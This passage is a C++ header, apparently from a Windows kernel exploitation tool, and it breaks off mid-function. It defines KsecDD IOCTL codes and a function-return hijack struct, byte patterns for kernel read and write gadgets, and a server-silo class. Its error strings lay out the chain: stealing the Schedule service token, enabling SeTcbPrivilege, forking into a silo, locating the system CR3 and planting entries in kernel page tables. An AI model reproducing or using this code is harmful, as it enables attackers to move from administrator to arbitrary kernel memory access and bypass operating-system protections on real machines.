#pragma once

#include <Windows.h>
#include <winternl.h>
#include <strsafe.h>
#include <TlHelp32.h>
#include <winnt.h>
#include <vector>
#include <cstdio>
#include <new>
#include "ia32.hpp"
#include <winioctl.h>
#include <immintrin.h>
#include <ShlObj.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "Shell32.lib")


// ============================================================
// NT status codes and constants
// ============================================================
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#endif
#ifndef STATUS_PROCESS_CLONED
#define STATUS_PROCESS_CLONED ((NTSTATUS)0x00000129L)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_BUFFER_TOO_SMALL
#define STATUS_BUFFER_TOO_SMALL ((NTSTATUS)0xC0000023L)
#endif

#define SystemModuleInformation 11
#define FileIoCompletionNotificationInformation 41

#define PsAttributeStdHandleInfo 10
#define PsAttributeJobList 19

#define PROCESS_CREATE_FLAGS_INHERIT_HANDLES 0x00000004

#define JobObjectSiloRootDirectory 37
#define JobObjectServerSiloInitialize 40
#define JobObjectContainerTelemetryId 44
#define JobObjectSiloSystemRoot 45

#define JOB_OBJECT_LIMIT_SILO_READY 0x00400000

#define SILO_OBJECT_ROOT_DIRECTORY_SHADOW_ROOT 0x00000001
#define SILO_OBJECT_ROOT_DIRECTORY_INITIALIZE 0x00000002
#define SILO_OBJECT_ROOT_DIRECTORY_SHADOW_DOS_DEVICES 0x00000004
#define SILO_OBJECT_ROOT_DIRECTORY_ALL SILO_OBJECT_ROOT_DIRECTORY_SHADOW_ROOT | SILO_OBJECT_ROOT_DIRECTORY_INITIALIZE | SILO_OBJECT_ROOT_DIRECTORY_SHADOW_DOS_DEVICES

#define PS_ATTRIBUTE_NUMBER_MASK 0x0000ffff
#define PS_ATTRIBUTE_THREAD 0x00010000
#define PS_ATTRIBUTE_INPUT 0x00020000
#define PS_ATTRIBUTE_ADDITIVE 0x00040000

#define PsAttributeValue(Number, Thread, Input, Additive) \
    (((Number) & PS_ATTRIBUTE_NUMBER_MASK) | \
    ((Thread) ? PS_ATTRIBUTE_THREAD : 0) | \
    ((Input) ? PS_ATTRIBUTE_INPUT : 0) | \
    ((Additive) ? PS_ATTRIBUTE_ADDITIVE : 0))

#define PS_ATTRIBUTE_JOB_LIST \
    PsAttributeValue(PsAttributeJobList, FALSE, TRUE, FALSE)


// ============================================================
// NT API declarations (extern "C" linkage required)
// ============================================================
extern "C" NTSTATUS NTAPI NtAllocateUserPhysicalPagesEx(
    HANDLE ProcessHandle,
    PULONG_PTR NumberOfPages,
    PULONG_PTR UserPfnArray,
    PMEM_EXTENDED_PARAMETER ExtendedParameters,
    ULONG ExtendedParameterCount
);

extern "C" NTSTATUS NTAPI RtlAdjustPrivilege(
    ULONG Privilege,
    BOOLEAN Enable,
    BOOLEAN CurrentThread,
    PBOOLEAN Enabled
);

#ifdef __cplusplus
extern "C" {
#endif

    struct SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX {
        PVOID Object;
        ULONG_PTR UniqueProcessId;
        ULONG_PTR HandleValue;
        ULONG GrantedAccess;
        USHORT CreatorBackTraceIndex;
        USHORT ObjectTypeIndex;
        ULONG HandleAttributes;
        ULONG Reserved;
    };

    struct SYSTEM_HANDLE_INFORMATION_EX {
        ULONG_PTR NumberOfHandles;
        ULONG_PTR Reserved;
        SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX Handles[1];
    };

    typedef struct _RTL_PROCESS_MODULE_INFORMATION
    {
        HANDLE Section;
        PVOID MappedBase;
        PVOID ImageBase;
        ULONG ImageSize;
        ULONG Flags;
        USHORT LoadOrderIndex;
        USHORT InitOrderIndex;
        USHORT LoadCount;
        USHORT OffsetToFileName;
        UCHAR FullPathName[256];
    } RTL_PROCESS_MODULE_INFORMATION, * PRTL_PROCESS_MODULE_INFORMATION;

    typedef struct _RTL_PROCESS_MODULES
    {
        ULONG NumberOfModules;
        RTL_PROCESS_MODULE_INFORMATION Modules[1];
    } RTL_PROCESS_MODULES, * PRTL_PROCESS_MODULES;

    typedef struct _PS_ATTRIBUTE
    {
        ULONG_PTR Attribute;
        SIZE_T Size;
        union
        {
            ULONG_PTR Value;
            PVOID ValuePtr;
        };
        PSIZE_T ReturnLength;
    } PS_ATTRIBUTE, * PPS_ATTRIBUTE;

    typedef struct _PS_ATTRIBUTE_LIST
    {
        SIZE_T TotalLength;
        PS_ATTRIBUTE Attributes[1];
    } PS_ATTRIBUTE_LIST, * PPS_ATTRIBUTE_LIST;

    typedef struct _PS_STD_HANDLE_INFO
    {
        union
        {
            ULONG Flags;
            struct
            {
                ULONG StdHandleState : 2;
                ULONG PseudoHandleMask : 3;
            };
        };
        ULONG StdHandleSubsystemType;
    } PS_STD_HANDLE_INFO, * PPS_STD_HANDLE_INFO;

    typedef enum _PS_STD_HANDLE_STATE
    {
        PsNeverDuplicate,
        PsRequestDuplicate,
        PsAlwaysDuplicate,
        PsMaxStdHandleStates
    } PS_STD_HANDLE_STATE;

    typedef enum _PS_CREATE_STATE
    {
        PsCreateInitialState,
        PsCreateFailOnFileOpen,
        PsCreateFailOnSectionCreate,
        PsCreateFailExeFormat,
        PsCreateFailMachineMismatch,
        PsCreateFailExeName,
        PsCreateSuccess,
        PsCreateMaximumStates
    } PS_CREATE_STATE;

    typedef struct _PS_CREATE_INFO
    {
        SIZE_T Size;
        PS_CREATE_STATE State;
        union
        {
            struct
            {
                union
                {
                    ULONG InitFlags;
                    struct
                    {
                        UCHAR WriteOutputOnExit : 1;
                        UCHAR DetectManifest : 1;
                        UCHAR IFEOSkipDebugger : 1;
                        UCHAR IFEODoNotPropagateKeyState : 1;
                        UCHAR SpareBits1 : 4;
                        UCHAR SpareBits2 : 8;
                        USHORT ProhibitedImageCharacteristics : 16;
                    };
                };
                ACCESS_MASK AdditionalFileAccess;
            } InitState;

            struct
            {
                HANDLE FileHandle;
            } FailSection;

            struct
            {
                USHORT DllCharacteristics;
            } ExeFormat;

            struct
            {
                HANDLE IFEOKey;
            } ExeName;

            struct
            {
                union
                {
                    ULONG OutputFlags;
                    struct
                    {
                        UCHAR ProtectedProcess : 1;
                        UCHAR AddressSpaceOverride : 1;
                        UCHAR DevOverrideEnabled : 1;
                        UCHAR ManifestDetected : 1;
                        UCHAR ProtectedProcessLight : 1;
                        UCHAR SpareBits1 : 3;
                        UCHAR SpareBits2 : 8;
                        USHORT SpareBits3 : 16;
                    };
                };
                HANDLE FileHandle;
                HANDLE SectionHandle;
                ULONGLONG UserProcessParametersNative;
                ULONG UserProcessParametersWow64;
                ULONG CurrentParameterFlags;
                ULONGLONG PebAddressNative;
                ULONG PebAddressWow64;
                ULONGLONG ManifestAddress;
                ULONG ManifestSize;
            } SuccessState;
        };
    } PS_CREATE_INFO, * PPS_CREATE_INFO;

#define FILE_SKIP_COMPLETION_PORT_ON_SUCCESS 0x1
#define FILE_SKIP_SET_EVENT_ON_HANDLE 0x2
#define FILE_SKIP_SET_USER_EVENT_ON_FAST_IO 0x4

    typedef struct _FILE_IO_COMPLETION_NOTIFICATION_INFORMATION
    {
        ULONG Flags;
    } FILE_IO_COMPLETION_NOTIFICATION_INFORMATION, * PFILE_IO_COMPLETION_NOTIFICATION_INFORMATION;

    typedef struct _SILOOBJECT_ROOT_DIRECTORY
    {
        union
        {
            ULONG ControlFlags;
            UNICODE_STRING Path;
        };
    } SILOOBJECT_ROOT_DIRECTORY, * PSILOOBJECT_ROOT_DIRECTORY;

    typedef struct _SERVERSILO_INIT_INFORMATION
    {
        HANDLE DeleteEvent;
        BOOLEAN IsDownlevelContainer;
    } SERVERSILO_INIT_INFORMATION, * PSERVERSILO_INIT_INFORMATION;

    typedef struct _JOBOBJECT_EXTENDED_LIMIT_INFORMATION_V2
    {
        JOBOBJECT_BASIC_LIMIT_INFORMATION BasicLimitInformation;
        IO_COUNTERS IoInfo;
        SIZE_T ProcessMemoryLimit;
        SIZE_T JobMemoryLimit;
        SIZE_T PeakProcessMemoryUsed;
        SIZE_T PeakJobMemoryUsed;
        SIZE_T JobTotalMemoryLimit;
    } JOBOBJECT_EXTENDED_LIMIT_INFORMATION_V2, * PJOBOBJECT_EXTENDED_LIMIT_INFORMATION_V2;

    _Success_(return != 0)
        _Must_inspect_result_
        NTSYSAPI
        BOOLEAN
        NTAPI
        RtlCreateUnicodeString(
            _Out_ PUNICODE_STRING DestinationString,
            _In_z_ PCWSTR SourceString
        );

    NTSYSAPI
        PIMAGE_NT_HEADERS
        NTAPI
        RtlImageNtHeader(
            IN PVOID ModuleAddress
        );

    NTSYSCALLAPI
        NTSTATUS
        NTAPI
        NtCreateUserProcess(
            _Out_ PHANDLE ProcessHandle,
            _Out_ PHANDLE ThreadHandle,
            _In_ ACCESS_MASK ProcessDesiredAccess,
            _In_ ACCESS_MASK ThreadDesiredAccess,
            _In_opt_ POBJECT_ATTRIBUTES ProcessObjectAttributes,
            _In_opt_ POBJECT_ATTRIBUTES ThreadObjectAttributes,
            _In_ ULONG ProcessFlags,
            _In_ ULONG ThreadFlags,
            _In_opt_ PVOID ProcessParameters,
            _Inout_ PPS_CREATE_INFO CreateInfo,
            _In_opt_ PPS_ATTRIBUTE_LIST AttributeList
        );

    NTSYSCALLAPI NTSTATUS NTAPI NtTerminateProcess(
        _In_opt_ HANDLE ProcessHandle,
        _In_ NTSTATUS ExitStatus
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtImpersonateThread(
        _In_ HANDLE ServerThreadHandle,
        _In_ HANDLE ClientThreadHandle,
        _In_ PSECURITY_QUALITY_OF_SERVICE SecurityQos
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtOpenEvent(
        _Out_ PHANDLE EventHandle,
        _In_ ACCESS_MASK DesiredAccess,
        _In_ POBJECT_ATTRIBUTES ObjectAttributes
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtSetEvent(
        _In_ HANDLE EventHandle,
        _Out_opt_ PLONG PreviousState
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtOpenDirectoryObject(
        _Out_ PHANDLE DirectoryHandle,
        _In_ ACCESS_MASK DesiredAccess,
        _In_ POBJECT_ATTRIBUTES ObjectAttributes
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtCreateDirectoryObjectEx(
        _Out_ PHANDLE DirectoryHandle,
        _In_ ACCESS_MASK DesiredAccess,
        _In_ POBJECT_ATTRIBUTES ObjectAttributes,
        _In_ HANDLE ShadowDirectoryHandle,
        _In_ ULONG Flags
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtSetInformationFile(
        _In_ HANDLE FileHandle,
        _Out_ PIO_STATUS_BLOCK IoStatusBlock,
        _In_reads_bytes_(Length) PVOID FileInformation,
        _In_ ULONG Length,
        _In_ FILE_INFORMATION_CLASS FileInformationClass
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtCreateJobObject(
        _Out_ PHANDLE JobHandle,
        _In_ ACCESS_MASK DesiredAccess,
        _In_opt_ POBJECT_ATTRIBUTES ObjectAttributes
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtSetInformationJobObject(
        _In_ HANDLE JobHandle,
        _In_ JOBOBJECTINFOCLASS JobObjectInformationClass,
        _In_reads_bytes_(JobObjectInformationLength) PVOID JobObjectInformation,
        _In_ ULONG JobObjectInformationLength
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtQueryInformationJobObject(
        _In_opt_ HANDLE JobHandle,
        _In_ JOBOBJECTINFOCLASS JobObjectInformationClass,
        _Out_writes_bytes_(JobObjectInformationLength) PVOID JobObjectInformation,
        _In_ ULONG JobObjectInformationLength,
        _Out_opt_ PULONG ReturnLength
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtTerminateJobObject(
        _In_ HANDLE JobHandle,
        _In_ NTSTATUS ExitStatus
    );

    NTSYSCALLAPI NTSTATUS NTAPI NtAssignProcessToJobObject(
        _In_ HANDLE JobHandle,
        _In_ HANDLE ProcessHandle
    );

#ifdef __cplusplus
}
#endif


// ============================================================
// Kernel struct mirrors
// ============================================================

struct _DISPATCHER_HEADER
{
    union
    {
        volatile LONG Lock;
        LONG LockNV;
        struct
        {
            UCHAR Type;
            UCHAR Signalling;
            UCHAR Size;
            UCHAR Reserved1;
        };
        struct
        {
            UCHAR TimerType;
            union
            {
                UCHAR TimerControlFlags;
                struct
                {
                    UCHAR Absolute : 1;
                    UCHAR Wake : 1;
                    UCHAR EncodedTolerableDelay : 6;
                };
            };
            UCHAR Hand;
            union
            {
                UCHAR TimerMiscFlags;
                struct
                {
                    UCHAR Index : 6;
                    UCHAR Inserted : 1;
                    volatile UCHAR Expired : 1;
                };
            };
        };
        struct
        {
            UCHAR Timer2Type;
            union
            {
                UCHAR Timer2Flags;
                struct
                {
                    UCHAR Timer2Inserted : 1;
                    UCHAR Timer2Expiring : 1;
                    UCHAR Timer2CancelPending : 1;
                    UCHAR Timer2SetPending : 1;
                    UCHAR Timer2Running : 1;
                    UCHAR Timer2Disabled : 1;
                    UCHAR Timer2ReservedFlags : 2;
                };
            };
            UCHAR Timer2ComponentId;
            UCHAR Timer2RelativeId;
        };
        struct
        {
            UCHAR QueueType;
            union
            {
                UCHAR QueueControlFlags;
                struct
                {
                    UCHAR Abandoned : 1;
                    UCHAR DisableIncrement : 1;
                    UCHAR QueueReservedControlFlags : 6;
                };
            };
            UCHAR QueueSize;
            UCHAR QueueReserved;
        };
        struct
        {
            UCHAR ThreadType;
            UCHAR ThreadReserved;
            union
            {
                UCHAR ThreadControlFlags;
                struct
                {
                    UCHAR CycleProfiling : 1;
                    UCHAR CounterProfiling : 1;
                    UCHAR GroupScheduling : 1;
                    UCHAR AffinitySet : 1;
                    UCHAR Tagged : 1;
                    UCHAR EnergyProfiling : 1;
                    UCHAR SchedulerAssist : 1;
                    UCHAR ThreadReservedControlFlags : 1;
                };
            };
            union
            {
                UCHAR DebugActive;
                struct
                {
                    UCHAR ActiveDR7 : 1;
                    UCHAR Instrumented : 1;
                    UCHAR Minimal : 1;
                    UCHAR Reserved4 : 2;
                    UCHAR AltSyscall : 1;
                    UCHAR Emulation : 1;
                    UCHAR Reserved5 : 1;
                };
            };
        };
        struct
        {
            UCHAR MutantType;
            UCHAR MutantSize;
            UCHAR DpcActive;
            UCHAR MutantReserved;
        };
    };
    LONG SignalState;
    struct _LIST_ENTRY WaitListHead;
};

struct _EX_PUSH_LOCK
{
    union
    {
        struct
        {
            ULONGLONG Locked : 1;
            ULONGLONG Waiting : 1;
            ULONGLONG Waking : 1;
            ULONGLONG MultipleShared : 1;
            ULONGLONG Shared : 60;
        };
        ULONGLONG Value;
        VOID* Ptr;
    };
};

struct _OBJECT_HEADER
{
    LONGLONG PointerCount;
    union
    {
        LONGLONG HandleCount;
        VOID* NextToFree;
    };
    struct _EX_PUSH_LOCK Lock;
    UCHAR TypeIndex;
    union
    {
        UCHAR TraceFlags;
        struct
        {
            UCHAR DbgRefTrace : 1;
            UCHAR DbgTracePermanent : 1;
        };
    };
    UCHAR InfoMask;
    union
    {
        UCHAR Flags;
        struct
        {
            UCHAR NewObject : 1;
            UCHAR KernelObject : 1;
            UCHAR KernelOnlyAccess : 1;
            UCHAR ExclusiveObject : 1;
            UCHAR PermanentObject : 1;
            UCHAR DefaultSecurityQuota : 1;
            UCHAR SingleHandleEntry : 1;
            UCHAR DeletedInline : 1;
        };
    };
    ULONG Reserved;
    union
    {
        struct _OBJECT_CREATE_INFORMATION* ObjectCreateInfo;
        VOID* QuotaBlockCharged;
    };
    VOID* SecurityDescriptor;
    BYTE Body[];
};

#pragma pack(push, 1)
typedef struct _HANDLE_TABLE_ENTRY
{
    union
    {
        struct
        {
            uint64_t Unlocked : 1;
            uint64_t RefCnt : 16;
            uint64_t Attributes : 3;
            uint64_t ObjectPointerBits : 44;
        };
        uint64_t RefCountField;
        uint64_t LowValue;
        void* InfoTable;
    };
    union
    {
        struct
        {
            uint32_t GrantedAccessBits : 25;
            uint32_t NoRightsUpgrade : 1;
            uint32_t Spare1 : 6;
            uint32_t Spare2;
        };
        uint64_t HighValue;
        struct _HANDLE_TABLE_ENTRY* NextFreeHandleEntry;
        struct _EXHANDLE
        {
            uint64_t TagBits : 2;
            uint64_t Index : 30;
            uint64_t Unused : 32;
        } LeafHandleValue;
    };
} HANDLE_TABLE_ENTRY, * PHANDLE_TABLE_ENTRY;
#pragma pack(pop)


// ============================================================
// KsecDD IOCTL definitions
// ============================================================
#define DD_KSEC_DEVICE_NAME_U L"\\Device\\KsecDD"
#define IOCTL_KSEC_CONNECT_LSA                      CTL_CODE(FILE_DEVICE_KSEC,  0, METHOD_BUFFERED,     FILE_WRITE_ACCESS )
#define IOCTL_KSEC_RNG                              CTL_CODE(FILE_DEVICE_KSEC,  1, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_RNG_REKEY                        CTL_CODE(FILE_DEVICE_KSEC,  2, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_ENCRYPT_MEMORY                   CTL_CODE(FILE_DEVICE_KSEC,  3, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_DECRYPT_MEMORY                   CTL_CODE(FILE_DEVICE_KSEC,  4, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_ENCRYPT_MEMORY_CROSS_PROC        CTL_CODE(FILE_DEVICE_KSEC,  5, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_DECRYPT_MEMORY_CROSS_PROC        CTL_CODE(FILE_DEVICE_KSEC,  6, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_ENCRYPT_MEMORY_SAME_LOGON        CTL_CODE(FILE_DEVICE_KSEC,  7, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_DECRYPT_MEMORY_SAME_LOGON        CTL_CODE(FILE_DEVICE_KSEC,  8, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_FIPS_GET_FUNCTION_TABLE          CTL_CODE(FILE_DEVICE_KSEC,  9, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_ALLOC_POOL                       CTL_CODE(FILE_DEVICE_KSEC, 10, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_FREE_POOL                        CTL_CODE(FILE_DEVICE_KSEC, 11, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_COPY_POOL                        CTL_CODE(FILE_DEVICE_KSEC, 12, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_DUPLICATE_HANDLE                 CTL_CODE(FILE_DEVICE_KSEC, 13, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_REGISTER_EXTENSION               CTL_CODE(FILE_DEVICE_KSEC, 14, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_CLIENT_CALLBACK                  CTL_CODE(FILE_DEVICE_KSEC, 15, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_GET_BCRYPT_EXTENSION             CTL_CODE(FILE_DEVICE_KSEC, 16, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_GET_SSL_EXTENSION                CTL_CODE(FILE_DEVICE_KSEC, 17, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_GET_DEVICECONTROL_EXTENSION      CTL_CODE(FILE_DEVICE_KSEC, 18, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_ALLOC_VM                         CTL_CODE(FILE_DEVICE_KSEC, 19, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_FREE_VM                          CTL_CODE(FILE_DEVICE_KSEC, 20, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_COPY_VM                          CTL_CODE(FILE_DEVICE_KSEC, 21, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_CLIENT_FREE_VM                   CTL_CODE(FILE_DEVICE_KSEC, 22, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_INSERT_PROTECTED_PROCESS_ADDRESS CTL_CODE(FILE_DEVICE_KSEC, 23, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_REMOVE_PROTECTED_PROCESS_ADDRESS CTL_CODE(FILE_DEVICE_KSEC, 24, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_GET_BCRYPT_EXTENSION2            CTL_CODE(FILE_DEVICE_KSEC, 25, METHOD_BUFFERED,     FILE_ANY_ACCESS )
#define IOCTL_KSEC_IPC_GET_QUEUED_FUNCTION_CALLS    CTL_CODE(FILE_DEVICE_KSEC, 26, METHOD_OUT_DIRECT,   FILE_ANY_ACCESS )
#define IOCTL_KSEC_IPC_SET_FUNCTION_RETURN          CTL_CODE(FILE_DEVICE_KSEC, 27, METHOD_NEITHER,      FILE_ANY_ACCESS )
#define IOCTL_KSEC_AUDIT_SELFTEST_SUCCESS           CTL_CODE(FILE_DEVICE_KSEC, 28, METHOD_NEITHER,      FILE_ANY_ACCESS )
#define IOCTL_KSEC_AUDIT_SELFTEST_FAILURE           CTL_CODE(FILE_DEVICE_KSEC, 29, METHOD_BUFFERED,     FILE_ANY_ACCESS )

#define KSEC_EVENT_NAME_U L"\\SECURITY\\LSA_AUTHENTICATION_INITIALIZED"

typedef struct _FUNCTION_RETURN
{
    PVOID Function;
    PVOID Argument;
    PVOID UNK1;
    PVOID UNK2;
    PVOID UNK3;
    PVOID UNK4;
    PVOID UNK5;
    PVOID UNK6;
    PVOID UNK7;
} FUNCTION_RETURN, * PFUNCTION_RETURN;

typedef struct _SET_FUNCTION_RETURN_REQ
{
    PFUNCTION_RETURN FunctionReturn;
    union {
        DWORD Value;
        unsigned long long ret_value;
    };
} SET_FUNCTION_RETURN_REQ, * PSET_FUNCTION_RETURN_REQ;

constexpr uint64_t canonicalize_address(uint64_t addr) {
    return (addr & 0x800000000000) ? (addr | 0xFFFF800000000000) : (addr & 0x00007FFFFFFFFFFF);
}

struct ImageSectionHeaderInfo
{
    CHAR Name[9];
    DWORD VirtualAddress;
    DWORD VirtualSize;
    DWORD Characteristics;
};


// ============================================================
// namespace wec
// ============================================================
namespace wec {

#define PATTERN_READ_MEMORY { 0x48, 0x8B, 0x11, 0x8B, 0x41, 0x18, 0x89, 0x41, 0x0C }
#define PATTERN_WRITE_MEMORY { 0x8B, 0x41, 0x0C, 0x48, 0x8B, 0x11, 0x89, 0x41, 0x18, 0x8B, 0x41, 0x10 }
#define LOOKASIDE_CALL_PATTERN_FINDER { 0x45, 0x8B, 0xC8, 0x4C, 0x8B, 0xC2, 0x8B, 0x51, 0x08, 0x48, 0x8B, 0x4B, 0x08 }
// Marker the silo child writes into the shared backup page (pdptes entry 9) to
// prove entries 7-8 carry the pristine ksecdd lookaside SLIST head snapshot.
static constexpr uint64_t kLookasideHeadBackupMagic = 0x4C4C4143424B4553ULL;

    enum class hyperspace_status {
        not_ready = -1,
        ready = 0,
        mapped,
        destroyed
    };

    constexpr uint64_t hyperspace_phys_limit = 512ULL * 1024 * 1024 * 1024; // 512GB

    enum class wec_error : int {
        success = 0,
        // constructor errors
        privilege_failed = 1,
        service_token_failed = 2,
        tcb_privilege_failed = 3,
        lock_mem_priv_failed = 4,
        impersonate_failed = 5,
        kernel_module_not_found = 6,
        gadget_not_found = 7,
        export_resolve_failed = 8,
        // setup errors
        silo_init_failed = 9,
        fork_failed = 10,
        pdptes_alloc_failed = 11,
        pdptes_lock_failed = 12,
        revert_impersonate_failed = 13,
        // silo child errors (negative exit codes)
        silo_lsa_connect = 14,
        silo_handle_not_set = 15,
        silo_bsod_fix = 16,
        silo_disconnect = 17,
        silo_system_eprocess = 18,
        silo_system_cr3 = 19,
        silo_virtual_cr3 = 20,
        silo_vtop_vars = 21,
        silo_empty_entries = 22,
        silo_parent_cr3 = 23,
        silo_activelink_offset = 24,
        silo_pdpte_phys = 25,
        silo_no_parent_slot = 26,
        // generic
        silo_unknown = 27,
        fork_ntstatus = 28,
        silo_timeout = 29,
        bitmap_backend_failed = 30,
    };

    static const char* error_string(wec_error e) {
        switch (e) {
        case wec_error::success:                  return "success";
        case wec_error::privilege_failed:         return "failed to acquire SeImpersonatePrivilege or SeDebugPrivilege (run as admin)";
        case wec_error::service_token_failed:     return "failed to open Schedule service token (run as admin)";
        case wec_error::tcb_privilege_failed:     return "failed to enable SeTcbPrivilege on service token (run as admin)";
        case wec_error::lock_mem_priv_failed:     return "failed to enable SeLockMemoryPrivilege on service token (run as admin)";
        case wec_error::impersonate_failed:       return "failed to impersonate service token (run as admin)";
        case wec_error::kernel_module_not_found:  return "failed to find kernel module base address";
        case wec_error::gadget_not_found:         return "failed to find gadget pattern in kernel module";
        case wec_error::export_resolve_failed:    return "failed to resolve kernel export";
        case wec_error::silo_init_failed:         return "failed to initialize server silo";
        case wec_error::fork_failed:              return "failed to fork process into silo";
        case wec_error::pdptes_alloc_failed:      return "failed to allocate pdptes page";
        case wec_error::pdptes_lock_failed:       return "failed to lock pdptes page in working set";
        case wec_error::revert_impersonate_failed:return "failed to revert impersonation after setup";
        case wec_error::silo_lsa_connect:         return "silo child: failed to connect to KsecDD (LSA)";
        case wec_error::silo_handle_not_set:      return "silo child: device handle not set after connect";
        case wec_error::silo_bsod_fix:            return "silo child: failed to patch lookaside callback";
        case wec_error::silo_disconnect:          return "silo child: failed to disconnect from KsecDD";
        case wec_error::silo_system_eprocess:     return "silo child: failed to find system EPROCESS";
        case wec_error::silo_system_cr3:          return "silo child: system CR3 is zero";
        case wec_error::silo_virtual_cr3:         return "silo child: MmGetVirtualForPhysical returned zero for system CR3";
        case wec_error::silo_vtop_vars:           return "silo child: failed to read MmGetVirtualForPhysical internal vars";
        case wec_error::silo_empty_entries:       return "silo child: no suitable PML4E with empty PDPT found in system page table";
        case wec_error::silo_parent_cr3:          return "silo child: parent process CR3 not found";
        case wec_error::silo_activelink_offset:   return "silo child: failed to read PID offset from PsGetProcessId";
        case wec_error::silo_pdpte_phys:          return "silo child: failed to translate pdptes to physical address";
        case wec_error::silo_no_parent_slot:      return "silo child: no empty PML4E slot (250-255) in parent page table";
        case wec_error::silo_unknown:             return "silo child: unknown error";
        case wec_error::fork_ntstatus:            return "NtCreateUserProcess failed";
        case wec_error::silo_timeout:            return "silo child did not signal completion";
        case wec_error::bitmap_backend_failed:   return "failed to initialize WEC bitmap backend";
        default:                                  return "unknown error";
        }
    }

    // Map silo child exit codes to wec_error
    static wec_error silo_exit_to_error(int32_t exit_code) {
        switch (exit_code) {
        case -1:  return wec_error::silo_lsa_connect;
        case -2:  return wec_error::silo_handle_not_set;
        case -3:  return wec_error::silo_bsod_fix;
        case -4:  return wec_error::silo_disconnect;
        case -5:  return wec_error::silo_system_eprocess;
        case -6:  return wec_error::silo_system_cr3;
        case -7:  return wec_error::silo_virtual_cr3;
        case -8:  return wec_error::silo_vtop_vars;
        case -9:  return wec_error::silo_empty_entries;
        case -10: return wec_error::silo_parent_cr3;
        case -11: return wec_error::silo_activelink_offset;
        case -12: return wec_error::silo_pdpte_phys;
        case -13: return wec_error::silo_no_parent_slot;
        default:  return wec_error::silo_unknown;
        }
    }


    // --- ServerSilo ---
    class ServerSilo
    {
    public:
        ServerSilo() {
            m_hServerSilo = NULL;
            m_hDeleteEvent = NULL;
            m_pwszRootDirectory = NULL;
            m_bIsInitialized = FALSE;

            if (!(m_hDeleteEvent = CreateEventW(NULL, TRUE, FALSE, NULL))) { printf("[!] silo: CreateEvent failed\n"); goto exit; }
            if (!this->create_silo(&m_hServerSilo)) { printf("[!] silo: create_silo failed\n"); goto exit; }
            if (!this->set_system_root(m_hServerSilo, NULL)) { printf("[!] silo: set_system_root failed\n"); goto exit; }
            if (!this->query_root_directory(m_hServerSilo, &m_pwszRootDirectory)) { printf("[!] silo: query_root_directory failed\n"); goto exit; }
            if (!this->create_device_directory(m_pwszRootDirectory)) { printf("[!] silo: create_device_directory failed\n"); goto exit; }
            if (!this->initialize(m_hServerSilo, m_hDeleteEvent)) { printf("[!] silo: initialize failed\n"); goto exit; }

            m_bIsInitialized = TRUE;

        exit:
            return;
        }

        ~ServerSilo() {
            if (m_hServerSilo)
            {
                this->terminate(m_hServerSilo, STATUS_SUCCESS);
                this->close(m_hServerSilo);
            }
            if (m_hDeleteEvent) CloseHandle(m_hDeleteEvent);
            if (m_pwszRootDirectory) free(m_pwszRootDirectory);
        }

        HANDLE get_handle() const { return m_hServerSilo; }
        LPWSTR get_root_directory() const { return m_pwszRootDirectory; }
        bool is_initialized() const { return m_bIsInitialized; }

    private:
        HANDLE m_hServerSilo{};
        HANDLE m_hDeleteEvent{};
        LPWSTR m_pwszRootDirectory{};
        BOOL m_bIsInitialized{};

        BOOL create_job(OUT PHANDLE Job, IN ACCESS_MASK Access) {
            HANDLE hJob = NULL;
            *Job = NULL;
            NTSTATUS st = NtCreateJobObject(&hJob, Access, NULL);
            if (!NT_SUCCESS(st)) { printf("[!] silo: NtCreateJobObject = 0x%lX\n", (unsigned long)(uint32_t)st); return FALSE; }
            *Job = hJob;
            return TRUE;
        }

        BOOL set_limit_flags(IN HANDLE Job, IN DWORD Flags) {
            JOBOBJECT_EXTENDED_LIMIT_INFORMATION_V2 info{};
            info.BasicLimitInformation.LimitFlags = Flags;
